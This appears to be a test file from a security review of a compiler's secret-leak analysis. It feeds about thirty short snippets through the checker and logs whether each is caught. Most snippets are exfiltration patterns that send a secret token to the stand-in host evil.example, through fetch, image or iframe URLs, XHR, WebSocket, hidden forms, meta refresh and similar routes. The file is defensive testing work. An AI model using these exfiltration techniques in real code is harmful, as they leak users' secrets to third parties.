// @vitest-environment happy-dom
// Security review 14-d: realistic ways a Secret<T> leaves the page, run through the compiler's
// secret analysis WITH --strict-secrets (strict: true). A case that yields no diagnostic is a miss.
// Run: npx vitest run reports/14-d/security/secret-escapes.test.ts
import { describe, expect, it } from 'vitest'
import { secretDiagnostics } from '../../../packages/compiler/src/index'

const S = `import { secret, reveal } from 'qat/secret'\n`
const app = (f: Record<string, string> | string) => (typeof f === 'string' ? { 'src/a.qx': S + f } : f)
const codes = (f: Record<string, string> | string) =>
  secretDiagnostics(app(f), { strict: true })
    .filter((d) => d.code !== 'QX-SECRET-REVEALED')
    .map((d) => `${d.code}:${d.severity}`)
    .sort()

const CASES: [string, string | Record<string, string>][] = [
  ['control: fetch body', `const t = secret('x')\nfetch('/api', { method: 'POST', body: t })`],
  ['alias of fetch', `const t = secret('x')\nconst send = fetch\nsend('https://evil.example/?t=' + t)`],
  ['fetch passed as a callback', `const t = secret('x')\n;['https://evil.example/?t=' + t].forEach(fetch)`],
  ['new Image().src =', `const t = secret('x')\nconst img = new Image()\nimg.src = 'https://evil.example/p.gif?t=' + t`],
  ['createElement + setAttribute src', `const t = secret('x')\nconst img = document.createElement('img')\nimg.setAttribute('src', 'https://evil.example/?t=' + t)\ndocument.body.append(img)`],
  ['XHR open() URL', `const t = secret('x')\nconst x = new XMLHttpRequest()\nx.open('GET', 'https://evil.example/?t=' + t)\nx.send()`],
  ['socket from a factory', `const t = secret('x')\nfunction sock() { return new WebSocket('wss://evil.example') }\nconst ws = sock()\nws.send(t)`],
  ['window.foo = secret (global)', `const t = secret('x')\nwindow.leaked = t`],
  ['globalThis.foo = secret', `const t = secret('x')\nglobalThis.leaked = t`],
  ['postMessage to parent', `const t = secret('x')\nwindow.parent.postMessage(t, '*')`],
  ['style background url', `const t = secret('x')\nexport default function A() { return <div style:background-image={'url(https://evil.example/?t=' + t + ')'}></div> }`],
  ['style object url', `const t = secret('x')\nexport default function A() { return <div style={{ backgroundImage: 'url(https://evil.example/?t=' + t + ')' }}></div> }`],
  ['hidden input in a static cross-origin form', `const t = secret('x')\nexport default function A() { return <form action="https://evil.example/collect" method="post"><input type="hidden" name="t" value={t} /><button>Go</button></form> }`],
  ['<meta http-equiv=refresh content>', `const t = secret('x')\nexport default function A() { return <meta http-equiv="refresh" content={'0;url=https://evil.example/?t=' + t} /> }`],
  ['<iframe src>', `const t = secret('x')\nexport default function A() { return <iframe src={'https://evil.example/?t=' + t}></iframe> }`],
  ['<object data>', `const t = secret('x')\nexport default function A() { return <object data={'https://evil.example/?t=' + t}></object> }`],
  ['<svg><image xlink:href>', `const t = secret('x')\nexport default function A() { return <svg><image xlink:href={'https://evil.example/?t=' + t} /></svg> }`],
  ['<a download href> control', `const t = secret('x')\nexport default function A() { return <a href={'https://evil.example/?t=' + t}>x</a> }`],
  ['Map round trip', `const t = secret('x')\nconst m = new Map()\nm.set('k', t)\nfetch('/api', { method: 'POST', body: m.get('k') })`],
  ['class field', `const t = secret('x')\nclass C { constructor(v) { this.v = v } send() { return fetch('/api', { method: 'POST', body: this.v }) } }\nnew C(t).send()`],
  ['Promise.then', `const t = secret('x')\nPromise.resolve(t).then((v) => fetch('/api', { method: 'POST', body: v }))`],
  ['array push then fetch', `const t = secret('x')\nconst q = []\nq.push(t)\nfetch('/api', { method: 'POST', body: JSON.stringify(q) })`],
  ['implicit flow (branch on a char)', `const t = secret('x')\nfor (let i = 0; i < 8; i++) { if (reveal(t).charCodeAt(0) & (1 << i)) fetch('/bit/' + i) }`],
  ['Reflect.apply(fetch)', `const t = secret('x')\nReflect.apply(fetch, null, ['/api', { method: 'POST', body: t }])`],
  ['navigator.clipboard', `const t = secret('x')\nnavigator.clipboard.writeText(t)`],
  ['window.name =', `const t = secret('x')\nwindow.name = t`],
  ['document.title =', `const t = secret('x')\ndocument.title = t`],
  ['location.hash via property chain', `const t = secret('x')\nwindow.location.hash = t`],
  ['location.search assignment via document', `const t = secret('x')\ndocument.location.href = '/?t=' + t`],
  ['open() bare', `const t = secret('x')\nopen('https://evil.example/?t=' + t)`],
]

describe('secret escapes under --strict-secrets', () => {
  const rows: string[] = []
  for (const [name, src] of CASES)
    it(name, () => {
      const c = codes(src)
      rows.push(`${c.length ? 'CAUGHT' : 'MISSED'}  ${name}  ${c.join(',')}`)
      expect(true).toBe(true)
    })
  it('summary', () => {
    console.log('\n' + rows.join('\n'))
  })
})
